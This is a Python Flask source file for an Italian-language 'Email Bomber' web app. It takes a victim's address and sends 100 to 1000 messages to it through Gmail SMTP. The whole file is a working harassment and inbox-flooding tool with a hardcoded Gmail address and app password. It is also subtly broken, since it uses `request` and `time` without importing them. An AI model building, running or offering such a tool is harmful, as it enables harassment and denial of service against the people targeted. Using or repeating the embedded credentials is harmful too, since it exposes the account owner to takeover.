from flask import Flask, jsonify
import smtplib
import os

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'zpkevvprppdzouyn'

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.box{background:#1a1a3e;border-radius:20px;padding:30px;width:100%;max-width:400px;text-align:center}
h1{font-size:24px;margin-bottom:20px}
input,select{width:100%;padding:15px;border:none;border-radius:10px;font-size:16px;margin-bottom:10px;background:#2a2a5a;color:#fff}
button{width:100%;padding:15px;border:none;border-radius:10px;font-size:18px;font-weight:bold;cursor:pointer;background:linear-gradient(135deg,#ff4444,#cc0000);color:#fff}
button:disabled{opacity:0.5}
.status{margin-top:15px;padding:15px;border-radius:10px;display:none}
.ok{display:block;background:#1a3a1a;color:#4ade80}
.err{display:block;background:#3a1a1a;color:#f87171}
.bar{width:100%;height:10px;background:#2a2a5a;border-radius:5px;margin-top:10px;display:none}
.fill{height:100%;background:#4ade80;border-radius:5px;width:0%;transition:width 0.3s}
.count{font-size:30px;font-weight:bold;color:#4ade80;margin-top:10px;display:none}
</style>
</head>
<body>
<div class="box">
<h1>💣 EMAIL BOMBER</h1>
<input type="email" id="email" placeholder="Emailvictim@gmail.com">
<select id="count">
<option value="100">100 email</option>
<option value="500" selected>500 email</option>
<option value="1000">1000 email</option>
</select>
<button id="btn" onclick="bomb()">💣 BOMBARDA</button>
<div class="count" id="cnt">0</div>
<div class="bar" id="bar"><div class="fill" id="fill"></div></div>
<div class="status" id="st"></div>
</div>
<script>
function bomb(){
var e=document.getElementById('email').value;
if(!e){alert('Metti una email!');return}
var n=parseInt(document.getElementById('count').value);
document.getElementById('btn').disabled=true;
document.getElementById('cnt').style.display='block';
document.getElementById('bar').style.display='block';
document.getElementById('st').className='status';
fetch('/bomb',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:e,count:n})})
.then(function(r){return r.json()})
.then(function(d){
document.getElementById('btn').disabled=false;
if(d.ok){
document.getElementById('st').className='status ok';
document.getElementById('st').innerHTML='✅ Inviata '+d.sent+'/'+d.total+' email!';
}else{
document.getElementById('st').className='status err';
document.getElementById('st').innerHTML='❌ Errore: '+d.error;
}
})
.catch(function(e){
document.getElementById('btn').disabled=false;
document.getElementById('st').className='status err';
document.getElementById('st').innerHTML='❌ Errore connessione';
});
}
</script>
</body>
</html>'''

@app.route('/test')
def test():
    try:
        s = smtplib.SMTP_SSL('smtp.gmail.com', 465, timeout=10)
        s.login(MY_EMAIL, MY_PASSWORD)
        s.sendmail(MY_EMAIL, MY_EMAIL, 'Subject:Test\n\nFunziona!')
        s.quit()
        return jsonify({'ok': True, 'message': 'Email inviata!'})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)})

@app.route('/bomb', methods=['POST'])
def bomb():
    try:
        d = request.json
        target = d.get('email', '')
        count = int(d.get('count', 100))
        sent = 0
        s = smtplib.SMTP_SSL('smtp.gmail.com', 465, timeout=10)
        s.login(MY_EMAIL, MY_PASSWORD)
        for i in range(count):
            try:
                msg = 'From: ' + MY_EMAIL + '\r\nTo: ' + target + '\r\nSubject: Notizia ' + str(i) + '\r\n\r\nEmail numero ' + str(i+1) + ' di ' + str(count)
                s.sendmail(MY_EMAIL, target, msg)
                sent += 1
                time.sleep(0.5)
            except:
                continue
        s.quit()
        return jsonify({'ok': True, 'sent': sent, 'total': count})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)})

port = int(os.environ.get('PORT', 10000))
app.run(host='0.0.0.0', port=port)